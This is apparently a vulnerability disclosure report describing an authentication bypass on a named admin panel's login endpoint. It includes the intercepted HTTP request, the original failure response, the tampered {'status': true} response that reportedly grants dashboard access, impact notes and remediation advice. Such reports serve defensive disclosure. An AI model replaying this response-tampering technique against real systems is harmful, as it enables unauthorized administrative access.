## Title
**Authentication Bypass in Admin Login Allows Unauthorized Administrative Account Access Using Invalid Credentials**

**Severity:** Critical

## Description

**Affected URL:** https://adminpanel.pwnedbox.site/  
**Affected Endpoint:** `POST /?action=login`  
**Affected Functionality:** Administrative Login

A critical authentication bypass vulnerability was identified in the administrative login functionality of the application.

The login endpoint accepts username and password parameters in JSON format. During testing, an authentication request using invalid credentials (`admin:admin`) returned an authentication failure response.

However, after modifying the server response from:

```json
{
  "status": false,
  "errorMessage": "Username and Password does not match."
}
```

to:

```json
{
  "status": true
}
```

the application accepted the modified authentication state and allowed successful access to the administrative dashboard.

This indicates that the application may rely on client-side authentication response validation rather than enforcing authentication and session authorization exclusively on the server.

As a result, an attacker could potentially bypass the administrative login mechanism without knowing valid administrator credentials.

## Steps to Reproduce

1. Navigate to https://adminpanel.pwnedbox.site/.

2. Open Burp Suite and intercept the login request.

3. Submit the following credentials:

   - **Username:** `admin`
   - **Password:** `admin`

4. Observe the intercepted request:

   **Request:**

   ```http
   POST /?action=login HTTP/2
   Host: adminpanel.pwnedbox.site
   Content-Type: application/json

   {"UserName":"admin","Password":"admin"}
   ```

5. Observe the original response:

   **Original Response:**

   ```json
   {
     "status": false,
     "errorMessage": "Username and Password does not match."
   }
   ```

6. Modify the authentication response in a controlled test environment:

   **Modified Response:**

   ```json
   {
     "status": true
   }
   ```

7. Forward the modified response to the application.

8. Observe that the application treats the authentication operation as successful and grants access to the administrative dashboard.

9. Verify whether protected administrative functionality and server-side endpoints are accessible without valid administrator credentials.

## POC (Proof of Concept)

### 1. Original Login Request

```http
POST /?action=login HTTP/2
Host: adminpanel.pwnedbox.site
Content-Type: application/json

{"UserName":"admin","Password":"admin"}
```

### 2. Original Server Response

```http
HTTP/2 200 OK
Content-Type: application/json

{
  "status": false,
  "errorMessage": "Username and Password does not match."
}
```

### 3. Modified Authentication Response

```http
HTTP/2 200 OK
Content-Type: application/json

{
  "status": true
}
```

### 4. Evidence

**Screenshot **

<img width="950" height="1078" alt="Screenshot 2026-12-01 112529" src="https://github.com/user-attachments/assets/96df00ca-68b0-4e88-82d9-65237fad4dfc" />
<img width="1917" height="1078" alt="Screenshot 2026-12-01 112521" src="https://github.com/user-attachments/assets/b93efcea-e879-4936-bc00-7eedc12dda55" />
<img width="1917" height="992" alt="Screenshot 2026-12-01 112508" src="https://github.com/user-attachments/assets/6a14d8db-ff18-4154-b1f2-ffe65e3fb42d" />


**Video PoC:**

```http
https://drive.google.com/file/d/1ScBZn75Qh1pJ4BbtCxMOOEketgaprf3l/view?usp=sharing

```

## Impact

This vulnerability can lead to a complete compromise of the administrative account if the application accepts client-controlled authentication state and does not independently enforce authentication on protected server-side resources.

An attacker exploiting this vulnerability could potentially:

- **Administrative Account Takeover:** Gain unauthorized access to the administrative dashboard without knowing legitimate administrator credentials.
- **Authentication Bypass:** Circumvent the application's username and password verification mechanism.
- **Unauthorized Administrative Access:** Access privileged functionality and administrative resources.
- **Sensitive Information Disclosure:** Potentially access confidential user information, application data, and administrative records.
- **Unauthorized Modifications:** Modify application settings, user accounts, or other administrative configurations.
- **Further Application Compromise:** Abuse administrative privileges to compromise the confidentiality, integrity, and availability of the application.

**Severity: Critical**

Successful exploitation resulting in unauthorized access to the administrative dashboard represents a critical security risk because it bypasses the primary authentication mechanism protecting privileged functionality.

## Remediation

1. Enforce all authentication checks exclusively on the server side.
2. Never trust client-controlled authentication responses or JavaScript variables to establish an authenticated session.
3. Create authenticated sessions only after successful server-side username and password verification.
4. Validate session identifiers on every administrative request.
5. Implement server-side role-based access control (RBAC) for all administrative endpoints.
6. Ensure that modifying the login response cannot grant access to protected resources.

## References

- OWASP Authentication Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html
- OWASP Authorization Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html
- CWE-287 – Improper Authentication: https://cwe.mitre.org/data/definitions/287.html
- CWE-602 – Client-Side Enforcement of Server-Side Security: https://cwe.mitre.org/data/definitions/602.html
